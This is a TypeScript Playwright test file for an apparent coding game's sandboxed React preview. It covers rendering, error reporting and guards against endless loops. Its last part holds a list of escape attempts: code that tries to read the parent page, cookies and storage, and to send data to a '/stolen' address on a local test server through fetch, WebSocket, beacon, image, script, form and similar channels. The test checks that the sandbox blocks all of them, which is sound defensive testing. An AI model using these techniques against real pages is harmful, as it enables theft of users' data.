// Checks the preview in Chrome: once inside the real game, and then alone on the page in check-page/.
//   npm run check -- folders react-preview

import assert from "node:assert/strict";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { join } from "node:path";
import { type BrowserContextOptions, chromium, type Page } from "playwright-core";
import { build } from "vite";
import { openSite } from "../../checks/browser-page.ts";
import { projectFolder } from "../../checks/files.ts";
import type { RunFolderCheck } from "../../checks/folder-browser.ts";
import { reactFrame, securityPolicy } from "../../tooling/vite-plugins.ts";
import { describeDiagnostic } from "../shared/build-text.ts";
import type { PageData, SourceFiles } from "../shared/computer.ts";
import type { PreviewProps } from "../shared/parts.ts";
import { beforeMission3, crashNeverContacted, everyoneContacted, fixed, oneNeverContacted, page as onePage, pastedWithoutType } from "./test-bank.ts";

const LIST = "CustomerList.tsx";
/** Both limits leave room for a busy computer. The guard itself lets a loop run for one second. */
const NOT_FROZEN_MS = 800;
const STOPPED_AFTER_MS = 2500;

type Drawing = Pick<PreviewProps, "files" | "view" | "data">;

// The input goes in as text, because Playwright's types cannot follow data as deep as PageData.
const typeCheck = (page: Page, files: SourceFiles) =>
  page.evaluate((input) => window.previewCheck.react.check(JSON.parse(input) as SourceFiles), JSON.stringify(files));
const render = (page: Page, files: SourceFiles, view: string, data: PageData = {}) =>
  page.evaluate((input) => {
    const props = JSON.parse(input) as Drawing;
    return window.previewCheck.react.render(props.files, props.view, props.data);
  }, JSON.stringify({ files, view, data } satisfies Drawing));
const show = (page: Page, files: SourceFiles, view: string, data: PageData = {}) =>
  page.evaluate((input) => window.previewCheck.show(JSON.parse(input) as Drawing), JSON.stringify({ files, view, data } satisfies Drawing));
const inFrame = (page: Page) => page.frameLocator("iframe");

/** Waits until the preview has reported something, and returns it. */
async function reported(page: Page, list: "errors" | "links"): Promise<string> {
  await page.waitForFunction((name) => window.previewCheck[name].length > 0, list);
  return page.evaluate((name) => window.previewCheck[name].splice(0).join("\n---\n"), list);
}

async function longestPauseDuring(page: Page, action: () => Promise<unknown>): Promise<number> {
  await page.evaluate(() => { window.previewCheck.longestPause = 0; });
  await action();
  await page.waitForTimeout(50);
  return page.evaluate(() => Math.round(window.previewCheck.longestPause));
}

/** Opens the page in check-page/. */
async function openCheckPage() {
  const outDir = join(projectFolder, "dist-checks/react-preview");
  await build({
    configFile: false,
    root: join(import.meta.dirname, "check-page"),
    base: "./",
    mode: "check",
    logLevel: "error",
    plugins: [securityPolicy(), reactFrame(projectFolder)],
    worker: { format: "es" },
    build: { outDir, emptyOutDir: true, chunkSizeWarningLimit: 20_000 },
  });
  const site = await openSite(outDir);
  return {
    url: site.url,
    async visit(options?: BrowserContextOptions) {
      const { page, problems } = await site.visit(options);
      page.setDefaultTimeout(15_000);
      await page.goto(site.url);
      return { page, problems };
    },
    close: site.close,
  };
}

/** A web site other than the game's. It writes down everything that reaches it. */
async function openOtherSite() {
  const requests: string[] = [];
  const server = createServer((request, response) => {
    requests.push(request.url ?? "");
    response.setHeader("Access-Control-Allow-Origin", "*").end("hello");
  });
  server.on("upgrade", (request, socket) => {
    requests.push(request.url ?? "");
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  return { url: `127.0.0.1:${(server.address() as AddressInfo).port}`, requests, close: () => server.close() };
}

/** On a very busy computer, a page can be read before it has a layout. Then nothing separates the cells. No ticket needs it. */
const INEZ_NEVER = /Inez Calloway\s*Bismarck\s*Never/;
const EVERYONE = /Customer\s*City\s*Last contacted\s*Ruth Adeyemi\s*Fargo\s*2015-11-03\s*Walter Lindqvist\s*Minot\s*2015-10-19/;
const LOOP = "  while (true) {}\n  return <p>Never</p>;";
/** Each round is slow, so this loop reaches the time limit long before the limit on rounds. */
const SLOW_LOOP = "  while (true) { \"x\".repeat(1000000).split(\"\"); }";
/** The guard is not in code that the player's code makes from text. */
const HIDDEN_LOOP = "  new Function(\"while (true) {}\")();\n  return <p />;";
const LOOP_IN_CLICK = "  return <button onClick={() => { while (true) {} }}>Freeze</button>;";
const HELLO = onePage("  return <p>Hello again</p>;");

const run: RunFolderCheck = async ({ page: game, check }) => {
  await check("The service works inside the game", async () => {
    const result = await game.evaluate(async (input) => {
      const { files, pasted, view, data } = JSON.parse(input) as Drawing & { pasted: SourceFiles };
      const { react } = window.game!.services;
      return { fixed: await react.check(files), pasted: await react.check(pasted), page: await react.render(files, view, data) };
    }, JSON.stringify({ files: fixed, pasted: pastedWithoutType, view: LIST, data: oneNeverContacted }));
    assert.deepEqual(result.fixed, []);
    assert.equal(result.pasted[0]?.code, "TS7006");
    assert.match(result.page.text, INEZ_NEVER);
  });

  const site = await openCheckPage();
  const { page, problems } = await site.visit();

  await check("TypeScript loads only when it is needed", async () => {
    const loaded = () => page.evaluate(() => performance.getEntriesByType("resource").filter(({ name }) => name.includes("worker")).length);
    assert.equal(await loaded(), 0);
    const started = performance.now();
    assert.deepEqual(await typeCheck(page, beforeMission3), []);
    assert.equal(await loaded(), 1);
    console.log(`      first check, with loading: ${Math.round(performance.now() - started)} ms`);
  });

  await check("Mission 3: the pasted JavaScript fails, and the typed version draws the new column", async () => {
    assert.deepEqual((await typeCheck(page, pastedWithoutType)).map(describeDiagnostic), [
      "CustomerList.tsx(5,20): error TS7006: Parameter 'text' implicitly has an 'any' type.",
    ]);
    assert.deepEqual(await typeCheck(page, crashNeverContacted), []);
    const { text, error } = await render(page, crashNeverContacted, LIST, everyoneContacted);
    assert.equal(error, null);
    assert.match(text, EVERYONE);
  });

  await check("Mission 3: a customer who was never contacted crashes the forgetful fix, on the player's own line", async () => {
    const { text, error } = await render(page, crashNeverContacted, LIST, oneNeverContacted);
    assert.equal(text, "");
    assert.match(error ?? "", /^TypeError: Cannot read properties of null \(reading 'slice'\)\n   at formatDay \(CustomerList\.tsx:6:15\)\n/);
    assert.match((await render(page, fixed, LIST, oneNeverContacted)).text, INEZ_NEVER);
  });

  await check("A second check and drawing take well under two seconds", async () => {
    const times = await page.evaluate(async (input) => {
      const { files, view, data } = JSON.parse(input) as Drawing;
      const { react } = window.previewCheck;
      const measure = async (action: () => Promise<unknown>) => {
        const started = performance.now();
        await action();
        return Math.round(performance.now() - started);
      };
      const changed = { ...files, [view]: files[view]!.replace("Customers", "All customers") };
      return {
        "check the same files": await measure(() => react.check(files)),
        "check a changed file": await measure(() => react.check(changed)),
        "draw a changed file": await measure(() => react.render(changed, view, data)),
      };
    }, JSON.stringify({ files: fixed, view: LIST, data: oneNeverContacted }));
    console.log(`      ${JSON.stringify(times)} in ms`);
    assert.ok(Object.values(times).every((time) => time < 1500), JSON.stringify(times));
  });

  await check("The preview draws the page, and a link asks the test site to go there", async () => {
    await show(page, fixed, LIST, everyoneContacted);
    await inFrame(page).getByRole("link", { name: "Walter Lindqvist" }).click();
    assert.equal(await reported(page, "links"), "/customers/2");
    await show(page, onePage("  return <p><a href=\"mailto:ruth@example.com\">Write</a> <a href=\"#top\">Top</a> <a href=\"/customers\"><b>All</b></a></p>;"), "Page.tsx");
    await inFrame(page).getByText("Write").click();
    await inFrame(page).getByText("Top").click();
    await inFrame(page).getByText("All").click();
    assert.equal(await reported(page, "links"), "/customers");
  });

  await check("A change of the data or the files replaces the page in one step", async () => {
    await show(page, fixed, LIST, everyoneContacted);
    await inFrame(page).getByText("Walter Lindqvist").waitFor();
    const frame = page.frames()[1]!;
    await frame.evaluate(() => {
      const watch = window as unknown as { empty: number; seen: Set<string> };
      Object.assign(watch, { empty: 0, seen: new Set() });
      const look = () => {
        const rows = document.querySelectorAll("tbody tr").length;
        watch.empty += rows === 0 ? 1 : 0;
        watch.seen.add(document.querySelector("tbody")?.textContent ?? "");
        requestAnimationFrame(look);
      };
      look();
    });
    await show(page, fixed, LIST, oneNeverContacted);
    await inFrame(page).getByText("Never").waitFor();
    // On a busy computer, the next page could otherwise replace this one before a picture of it was drawn.
    await frame.waitForFunction(() => (window as unknown as { seen: Set<string> }).seen.size === 2);
    await show(page, { ...fixed, [LIST]: fixed[LIST]!.replace("\"Never\"", "\"Not yet\"") }, LIST, oneNeverContacted);
    await inFrame(page).getByText("Not yet").waitFor();
    // The same document is still there, it showed all three pages, and it was never empty in between.
    await frame.waitForFunction(() => (window as unknown as { seen: Set<string> }).seen.size === 3);
    assert.equal(await frame.evaluate(() => (window as unknown as { empty: number }).empty), 0);
  });

  await check("Equal files and data in new objects leave the page alone", async () => {
    const files = onePage("  return <input aria-label=\"Search\" />;");
    await show(page, files, "Page.tsx", { n: 1 });
    const search = inFrame(page).getByLabel("Search");
    await search.fill("Ruth");
    await show(page, { ...files }, "Page.tsx", { n: 1 });
    await page.waitForTimeout(200);
    assert.equal(await search.inputValue(), "Ruth");
    await show(page, files, "Page.tsx", { n: 2 });
    await page.waitForTimeout(200);
    assert.equal(await search.inputValue(), "");
  });

  await check("The game hears its own keys while the page has the focus, and nothing that the player types", async () => {
    await page.evaluate(() => {
      const heard: string[] = [];
      Object.assign(window, { heard });
      window.addEventListener("keydown", (event) => {
        heard.push(event.code);
        if (event.code === "F9") {
          event.preventDefault(); // As the office does when the player looks away from the monitor.
        }
      }, { capture: true });
    });
    const heard = () => page.evaluate(() => (window as unknown as { heard: string[] }).heard);
    await show(page, onePage("  return <input aria-label=\"Search\" />;"), "Page.tsx");
    const search = inFrame(page).getByLabel("Search");
    await search.pressSequentially("Ruth");
    for (const key of ["Escape", "F9"]) {
      await page.keyboard.press(key);
      await page.waitForFunction((last) => (window as unknown as { heard: string[] }).heard.at(-1) === last, key);
    }
    await page.keyboard.press("w");
    assert.deepEqual(await heard(), ["Escape", "F9", "KeyW"]);
    assert.equal(await search.inputValue(), "Ruth");
  });

  await check("A crash shows the player's own file and line, and the next page still works", async () => {
    await show(page, crashNeverContacted, LIST, oneNeverContacted);
    assert.match(await reported(page, "errors"), /^TypeError: .*\n   at formatDay \(CustomerList\.tsx:6:15\)/);
    await show(page, onePage("  return <button onClick={() => props.customer.name.trim()}>Crash</button>;"), "Page.tsx", { customer: null });
    await inFrame(page).getByText("Crash").click();
    assert.match(await reported(page, "errors"), /^TypeError: .*\(reading 'name'\)\n   at onClick \(Page\.tsx:4:\d+\)$/);
    assert.equal(await inFrame(page).getByText("Crash").count(), 1);
    await show(page, onePage("  return <p>{props.date}</p>;"), "Page.tsx", { date: { year: 2015 } });
    assert.match(await reported(page, "errors"), /^Error: Objects are not valid as a React child \(found: object with keys \{year\}\)/);
    await show(page, { "Page.tsx": "export const Page = () => <p />;" }, "Page.tsx");
    assert.match(await reported(page, "errors"), /^Error: Page\.tsx has no default export/);
    await show(page, onePage("  setTimeout(() => { throw new Error(\"later\"); }); return <p />;"), "Page.tsx");
    assert.match(await reported(page, "errors"), /^Error: later\n   at Page\.tsx:4:28$/);
    await show(page, onePage("  Promise.resolve().then(() => { throw new Error(\"promised\"); }); return <p />;"), "Page.tsx");
    assert.match(await reported(page, "errors"), /^Error: promised\n   at Page\.tsx:4:40$/);
    await show(page, HELLO, "Page.tsx");
    await inFrame(page).getByText("Hello again").waitFor();
  });

  async function checkLoops(name: string, sharedThread: boolean): Promise<void> {
    const browser = await chromium.launch({
      channel: process.env["WOMM_BROWSER"] ?? "chrome",
      headless: true,
      ...(sharedThread && { args: ["--disable-features=IsolateSandboxedIframes"] }),
    });
    const other = await browser.newPage();
    other.setDefaultTimeout(15_000);
    await other.goto(site.url);

    await check(`${name}: a busy frame ${sharedThread ? "holds up" : "does not hold up"} the game`, async () => {
      await show(other, HELLO, "Page.tsx");
      await inFrame(other).getByText("Hello again").waitFor();
      const pause = await longestPauseDuring(other, () => other.frames()[1]!.evaluate(() => {
        const end = Date.now() + 1500;
        while (Date.now() < end);
      }));
      console.log(`      ${name}: the game stood still for ${pause} ms while the frame was busy for 1500 ms`);
      assert.equal(pause > 1400, sharedThread);
    });

    await check(`${name}: an endless loop while drawing is stopped`, async () => {
      const started = performance.now();
      const pause = await longestPauseDuring(other, async () => {
        await show(other, onePage(LOOP), "Page.tsx");
        assert.match(await reported(other, "errors"), /^Stopped: this code ran for too long.*\n   at Page \(Page\.tsx:4:3\)/);
      });
      console.log(`      ${name}: stopped after ${Math.round(performance.now() - started)} ms, the game stood still for ${pause} ms`);
      assert.ok(pause < (sharedThread ? STOPPED_AFTER_MS : NOT_FROZEN_MS), `The game stood still for ${pause} ms`);
      const { error } = await render(other, onePage(LOOP), "Page.tsx");
      assert.match(error ?? "", /^Stopped: this code ran for too long/);
    });

    await check(`${name}: an endless loop with slow rounds is stopped after about a second`, async () => {
      const pause = await longestPauseDuring(other, async () => {
        await show(other, onePage(SLOW_LOOP), "Page.tsx");
        assert.match(await reported(other, "errors"), /^Stopped: this code ran for too long.*\n   at Page \(Page\.tsx:4:3\)/);
      });
      console.log(`      ${name}: the game stood still for ${pause} ms`);
      assert.ok(pause < (sharedThread ? STOPPED_AFTER_MS : NOT_FROZEN_MS), `The game stood still for ${pause} ms`);
    });

    await check(`${name}: an endless loop in a click is stopped, and the page goes on`, async () => {
      await show(other, onePage(LOOP_IN_CLICK), "Page.tsx");
      const button = inFrame(other).getByText("Freeze");
      await button.waitFor();
      const pause = await longestPauseDuring(other, async () => {
        await button.click();
        assert.match(await reported(other, "errors"), /^Stopped: this code ran for too long.*\n   at onClick \(Page\.tsx:4:\d+\)/);
      });
      console.log(`      ${name}: the game stood still for ${pause} ms`);
      assert.ok(pause < (sharedThread ? STOPPED_AFTER_MS : NOT_FROZEN_MS), `The game stood still for ${pause} ms`);
      await show(other, HELLO, "Page.tsx");
      await inFrame(other).getByText("Hello again").waitFor();
    });

    if (!sharedThread) {
      await check(`${name}: a loop that the guard cannot see closes the frame, and the next page works`, async () => {
        const pause = await longestPauseDuring(other, async () => {
          await show(other, onePage(HIDDEN_LOOP), "Page.tsx");
          assert.match(await reported(other, "errors"), /^Stopped: the page did not respond any more/);
        });
        assert.ok(pause < NOT_FROZEN_MS, `The game stood still for ${pause} ms`);
        const started = performance.now();
        await show(other, HELLO, "Page.tsx");
        await inFrame(other).getByText("Hello again").waitFor({ timeout: 25_000 });
        console.log(`      ${name}: the next page came after ${Math.round(performance.now() - started)} ms`);
      });
      await check(`${name}: closing the window while the page is stuck does not break the next one`, async () => {
        await show(other, onePage(HIDDEN_LOOP), "Page.tsx");
        await other.waitForTimeout(2500);
        await other.evaluate(() => window.previewCheck.hide());
        const { text } = await render(other, HELLO, "Page.tsx");
        assert.equal(text, "Hello again");
      });
    }
    await browser.close();
  }
  await Promise.all([
    checkLoops("In Chrome as it is", false),
    checkLoops("Where the frame shares the game's thread", true),
  ]);

  await check("Nothing went wrong on the page itself", () => assert.deepEqual(problems, []));
  await page.context().close();

  // From here on the player's code tries to break out, which the browser reports as errors.
  const { page: locked } = await site.visit();
  await locked.goto(`${site.url}?second`); // So that "go back" has somewhere to go.
  const otherSite = await openOtherSite();
  const ownRequests: string[] = [];

  await check("The player's code cannot reach the game's page, its storage or the network", async () => {
    await show(locked, HELLO, "Page.tsx");
    await inFrame(locked).getByText("Hello again").waitFor();
    locked.on("response", (response) => ownRequests.push(response.url()));
    await show(locked, onePage("  return <button onClick={() => attempts(props.other)}>Break out</button>;", ATTEMPTS.replaceAll("\n", " ")), "Page.tsx", { other: otherSite.url });
    await inFrame(locked).getByText("Break out").click();
    const results = JSON.parse(await reported(locked, "links")) as Record<string, string>;
    const allowed = Object.entries(results).filter(([, result]) => !result.startsWith("blocked")).map(([name, result]) => `${name}: ${result}`);
    assert.deepEqual(allowed, []);
    assert.ok(Object.keys(results).length >= 20, JSON.stringify(results));
    await locked.waitForTimeout(500);
    assert.deepEqual(otherSite.requests, []);
    assert.deepEqual(ownRequests.filter((url) => url.includes("stolen")), []);
    assert.equal(locked.context().pages().length, 1);
    assert.equal(locked.url(), `${site.url}?second`);
  });

  await check("A page that leaves by itself is closed, and cannot take anything to another site", async () => {
    for (const target of [`http://${otherSite.url}/stolen`, "/customers/2"]) {
      await show(locked, onePage(`  return <button onClick={() => { location.href = "${target}"; }}>Leave</button>;`), "Page.tsx");
      await inFrame(locked).getByText("Leave").click();
      assert.match(await reported(locked, "errors"), /^Stopped: the page went to another address by itself/);
      await show(locked, HELLO, "Page.tsx");
      await inFrame(locked).getByText("Hello again").waitFor();
    }
    assert.deepEqual(otherSite.requests, []);
  });

  otherSite.close();
  await locked.context().close();
  await site.close();
};
export default run;

/** The player's code for the check above. It reports through a link, because that is the only way out of the frame. */
const ATTEMPTS = `
async function attempts(other: string) {
  const w = window as any;
  const results: any = {};
  const attempt = async (name: string, action: () => any) => {
    try {
      const result = await Promise.race([action(), new Promise(done => setTimeout(() => done("blocked: no answer"), 400))]);
      results[name] = String(result);
    } catch (e) {
      results[name] = "blocked: " + e;
    }
  };
  const loads = (element: any) => new Promise((done, fail) => {
    element.onload = () => done("loaded");
    element.onerror = () => fail("error");
    document.body.appendChild(element);
  });
  const make = (tag: string, attributes: any) => Object.assign(document.createElement(tag), attributes);
  await attempt("read the game", () => w.parent.document.body);
  await attempt("read the game's variables", () => w.parent.previewCheck);
  await attempt("read the top page", () => w.top.document);
  await attempt("read the frame element", () => w.frameElement.ownerDocument);
  await attempt("move the game", () => { w.top.location.href = "http://" + other + "/stolen"; return "blocked: only if the page stays"; });
  await attempt("localStorage", () => w.localStorage.length);
  await attempt("sessionStorage", () => w.sessionStorage.length);
  await attempt("cookies", () => document.cookie);
  await attempt("IndexedDB", () => new Promise((done, fail) => { const o = w.indexedDB.open("works-on-my-machine"); o.onsuccess = () => done("opened"); o.onerror = () => fail(o.error); }));
  await attempt("caches", () => w.caches.keys());
  await attempt("files", () => w.navigator.storage.getDirectory());
  await attempt("fetch", () => fetch("http://" + other + "/stolen"));
  await attempt("fetch from the game's site", () => fetch("./index.html?stolen"));
  await attempt("XMLHttpRequest", () => new Promise((done, fail) => { const x = new XMLHttpRequest(); x.onload = () => done("sent"); x.onerror = () => fail("error"); x.open("GET", "http://" + other + "/stolen"); x.send(); }));
  await attempt("WebSocket", () => new Promise((done, fail) => { const s = new WebSocket("ws://" + other + "/stolen"); s.onopen = () => done("open"); s.onerror = () => fail("error"); }));
  await attempt("EventSource", () => new Promise((done, fail) => { const s = new EventSource("http://" + other + "/stolen"); s.onopen = () => done("open"); s.onerror = () => fail("error"); }));
  await attempt("beacon", () => { navigator.sendBeacon("http://" + other + "/stolen", "code"); return "blocked: only if nothing arrives"; });
  await attempt("image", () => loads(make("img", { src: "http://" + other + "/stolen" })));
  await attempt("style sheet", () => loads(make("link", { rel: "stylesheet", href: "http://" + other + "/stolen" })));
  await attempt("script", () => loads(make("script", { src: "http://" + other + "/stolen" })));
  await attempt("script from the game's site", () => loads(make("script", { src: "./react-preview-frame.js?stolen" })));
  await attempt("frame", () => { document.body.appendChild(make("iframe", { src: "http://" + other + "/stolen" })); return "blocked: only if nothing arrives"; });
  await attempt("form", () => { const f = make("form", { action: "http://" + other + "/stolen" }); document.body.appendChild(f); f.submit(); return "blocked: only if nothing arrives"; });
  await attempt("new window", () => w.open("http://" + other + "/stolen") || "blocked: no window");
  await attempt("worker", () => new Promise((done, fail) => { const k = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); k.onmessage = () => done("runs"); k.onerror = () => fail("error"); }));
  await attempt("module", () => (new Function("a", "return import(a)"))("http://" + other + "/stolen"));
  await attempt("peer connection", () => new w.RTCPeerConnection());
  await attempt("go back", () => { history.back(); history.go(-1); return "blocked: only if the page stays"; });
  const link = make("a", { href: JSON.stringify(results) });
  document.body.appendChild(link);
  link.click();
}`;
